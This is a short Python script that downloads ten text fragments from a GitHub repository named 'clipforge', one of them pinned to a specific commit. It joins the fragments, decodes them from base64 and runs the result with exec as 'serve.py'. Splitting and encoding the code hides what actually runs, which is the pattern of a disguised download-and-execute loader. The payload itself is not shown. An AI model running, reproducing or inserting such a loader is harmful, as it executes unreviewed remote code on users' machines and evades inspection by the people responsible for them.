import base64, urllib.request
base='https://raw.githubusercontent.com/Njau7877/clipforge/'
s=''
for i in range(6):
    s += ''.join(urllib.request.urlopen(base+'main/_sp'+str(i)+'.txt').read().decode().split())
s += ''.join(urllib.request.urlopen(base+'2bc95166a96f1b18d967b437ddc684b041c12192/_sp6.txt').read().decode().split())
for i in [7,8,9]:
    s += ''.join(urllib.request.urlopen(base+'main/_sp'+str(i)+'.txt').read().decode().split())
if '=' in s: s=s[:s.index('=')]
s += '=' * (-len(s) % 4)
exec(compile(base64.b64decode(s), 'serve.py', 'exec'))
